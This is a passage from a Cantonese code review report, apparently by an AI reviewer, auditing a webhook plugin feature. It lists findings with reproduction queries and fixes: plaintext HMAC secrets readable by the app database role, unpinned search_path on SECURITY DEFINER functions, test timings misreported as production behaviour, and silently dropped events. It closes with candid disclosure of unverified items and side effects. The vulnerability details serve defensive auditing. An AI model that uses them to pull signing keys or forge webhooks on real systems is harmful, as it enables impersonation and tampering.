- **影響**：送出嘅簽名正確（AC-1 成立），但 **audit 欄位係假象** —— 事後無法用 DB 證明「送過乜、簽過乜」；`GET /api/v1/webhooks/deliveries` 對外回傳呢欄位會誤導排查。註：per-attempt 重新簽名本身係**好設計**（避免合法重試被 ±5 分鐘窗口誤殺），問題只係 DB 冇記低實際送出嘅簽名
- **建議**：`webhook_delivery_attempts` 加欄位存每次實際送出嘅 timestamp + signature

### F-MED-3 — `hmac_secret` 明文 at rest，而 `lt_app` 有 SELECT → 任何讀取面可直接攞走全部簽名密鑰

- **實測**：`SET SESSION AUTHORIZATION lt_app;` → `plugin_rows_visible=7, with_secret=7, all_64hex=t`；`has_table_privilege('lt_app','plugins','SELECT')=t`
- **影響**：DB owner／備份／SQL injection 即可攞晒全部插件簽名密鑰 → 可偽造 webhook 簽名（若接收端靠簽名認證）
- **備註**：作者喺交付報告 §4 **已如實披露**呢個取捨同「至少不可 API 回讀」嘅取捨方向 → 唔係隱瞞；但「`lt_app` 直接 SELECT 到」呢一點未被報告點出，建議連同 F-HIGH-3 一齊處理（密鑰唔喺 `lt_app` 可讀嘅表裏）
- **建議**：KMS envelope encryption，或將 secret 放入 `lt_app` 不可讀嘅表／view，dispatcher 經 SECURITY DEFINER 讀取

### F-MED-4 — 交付報告 AC-2 行的退避／timeout 數字同**生產預設**唔一致

- **報告寫**：`間隔 0.996/1.998/3.997s`、POS `無掛 104ms／有掛 109ms`、`timeout <1s`
- **實作**：生產 server 用 `DispatcherConfig::default()` → `request_timeout 5s`、`base_delay 60s`、`max_delay 3600s`（`dispatcher.rs:24-34`、`server.rs:93-96`）；`0.996/1.998/3.997s` 來自**測試專用 config**（`m00_us_007.rs:286-289` base 1s；`m07_unit.rs:67` `RetryPolicy::new(1s,5s,4)`）
- **我實測（真 server + 真 500 endpoint）**：`next_attempt_at` 實際間隔 **59.7s → 118.9s → 239.0s**，4 次後 dead_letter
- **影響**：機制（指數、有界、死信、重送）正確，但報告將**測試設定**寫成**系統行為**寫入 AC 對帳表 → 營運期望錯（例如以為 1 分鐘內死信，實際約 7 分鐘）；亦令「AC-2 PASS」呢個結論嘅證據強度下降
- **建議**：報告改寫成「生產 60/120/240s（上限 3600s）、timeout 5s；測試用 1s 基數加快測試」

### F-LOW-1 — `outbox_events.published_at` 被當派送游標，冇人訂閱都會 set → 非 v1 事件靜默被吞

- **位置**：`crates/lt-plugins/src/dispatcher.rs:152`（`update outbox_events set published_at=now() …` 喺插件 loop 之外，無論 `enqueued` 係 0 都會 set）
- **影響**：`catalog.import.completed` / `catalog.export.completed` 等**唔屬於 17 類 v1** 嘅事件會被標「已派送」但永遠冇送出；`plugins/EVENTS.md` 亦冇講明呢類事件唔派送。屬擴展性／文檔問題
- **建議**：只喺有實際 enqueue 時 set `published_at`，或明文記錄「未支援事件類型」清單

### F-LOW-2 — 9 個 SECURITY DEFINER 函式冇 `set search_path` pin

- **實測**：`proconfig` 全部 NULL（9/9）
- **備註**：同 repo 全域既有慣例一致（`crates/*/migrations` 全 repo **0 處** `set search_path`）→ 屬**既有技術債，唔係本 story 引入嘅回歸**；但本 story 新增咗 9 個 definer 函式，值得排入技術債
- **建議**：統一排期加上 `set search_path = pg_catalog, <schema>`

### F-LOW-3 — 前端測試只到 helper 層

- `web-admin/src/plugins.test.ts` 只有 4 條 `node:test`（helper 層），**冇** component render／真瀏覽器互動測試；`PluginsPage.tsx` 嘅 `selectedEvents` 預設硬寫 `["order.completed"]`
- **備註**：作者已如實標明「真瀏覽器點擊型 UI E2E 未做」✓（唔算隱瞞）；但按本 repo 對前端嘅標準（例如 US-005b 用真 Chrome 按壓時長矩陣），呢度仍係一個未覆蓋面

### F-LOW-4 — 環境殘留（已盡量清理）

- `lt_plugins_definer`（cluster 級 NOLOGIN role，migration 建立）→ 我**無** drop（避免影響其他 story／schema），與既有 `lt_*_definer` 一致
- `cargo test` 產生嘅 `lt_test_*` schema 殘留（repo 既有行為，已知，唔亂清）
- 我自己嘅 review schema `lt_rev007` **已 drop**、review `lt-server`／4 個 receiver **已關**、`rev007-jewelry-gia:review` image **已刪**、`/tmp/rev007-*` 臨時檔已清

### INFO-1 — 17 類事件嘅發射係既有 story 做咗，M07 新增係 registry + 派送層

`outbox_events` 係共享表（`lt-catalog` migration 建立），事件名同 payload M07 一個都無改 ✓；M07 新增 `event_schemas`（17 行 v1）+ dispatcher + webhook 派送 + 前端 + 示範插件。

### INFO-2 — 如實披露：我跑 `gen-openapi` 會就地重寫 `openapi/openapi.json`

`cargo run -p lt-api --bin gen-openapi` 嘅 stdout 只係 `wrote openapi/openapi.json`，即係**就地覆寫**倉庫檔案。我跑咗兩次，sha256 都係 `9d72e9e4497f7d07d6774e80d53027225e86326e`（= 倉庫現檔、= 作者 `reports/M00-US-007-openapi-diff.txt` 對應嘅內容，該檔 0 bytes）；最後 `diff -rq` 我個 review worktree vs 作者 worktree **全等** → 內容 byte-identical，**零實質改動**。

### INFO-3 — `required=None` 路由對插件 token 可達

`GET /api/v1/auth/me`、`GET /api/v1/meta` 無權限碼，插件 token 打得入（只讀自身身份／meta，唔構成越權）。屬「無權限碼路由」面，值得知。

---

## 4. 未核對／無法核對項（如實標）

| # | 項目 | 原因 |
| --- | --- | --- |
| 1 | **GitHub Actions 遠端 run** | 禁止 push，遠端 CI 無法觸發；本地已跑同等 fmt/clippy/test/OpenAPI/Redocly/frontend gate |
| 2 | **真瀏覽器點擊型 UI E2E** | repo 冇 Playwright、npm 安裝被攔截；前端只驗到 helper 層 + production build（作者同樣聲明未做） |
| 3 | **單次退避間隔嘅第二、三位數** | 我用 `plugin_schedule_retry` 把 retry 提前到期去觀察，**冇**真係等 60/120/240 秒逐次自然到期（受 10 分鐘指令上限同時間預算限制）；指數比例由 `plugin_record_failure` 嘅 `least(max, base*2^(attempt-1))` 公式 + 實測 59.7/118.9/239.0 佐證 |
| 4 | **多租戶正式部署下 F-HIGH-2 嘅實際外洩量** | 我係喺隔離 schema 內自建第二個 org + store 復現；冇喺真實多租戶 SaaS 環境量度 |
| 5 | **`/w/plugins` 真瀏覽器操作** | 見 #2 |
| 6 | **作者 `npm ci` 額度使用情況** | 我沿用現成 `web-admin/node_modules`，**未**跑 `npm ci`（額度未動）；作者聲稱 1/2 |
| 7 | **示範插件 npm install** | 零外部依賴，無需安裝 |
| 8 | **`lt_plugins_definer` role 嘅叢集殘留** | 見 F-LOW-4；我無 drop（怕影響其他 story），交由 coordinator 決定 |
| 9 | **其他 story 未同步成果** | 本 review worktree base 不含 M00-US-011（`lt-purchasing`）；M07 改動面已用作者基線 `/tmp/lt-base-us-007` 完整覆蓋，無交叉影響 |

---

## 5. 我做過嘅改動（合規聲明）

- **只寫咗** `reports/M00-US-007-review.md`（本檔）。所有 helper script 放咗 `/tmp`（review 結束已清）。
- **冇**改任何 code／migration／測試／`docs/**`／`prototype/**`／`openapi/openapi.json`／`web-admin/**`／`README.md`／`ENGINEERING.md`／根 `docker-compose*.yml`／`.env*`／`guides/**`／`infra/**`。
- **冇** `git add` / `commit` / `push` / `stash`，**冇**刪任何 repo 檔案。
- **冇**跑根 `docker compose`（worktree 冇 `.env`）；只跑過 `docker exec open-lemontree-postgres-1 psql`（隔離 schema `lt_rev007`）同示範插件目錄內嘅 `docker build`（已清理 image）。
- `cargo test --workspace` 用咗 **1/2** 次；`npm ci` **0/2** 次；冇任何指令超過 10 分鐘。
- 唯一副作用：`gen-openapi` 就地重寫 `openapi/openapi.json`（內容 byte-identical，見 INFO-2）；`lt_rev007` schema 已 drop；自己嘅 server／receiver／image 已清理。
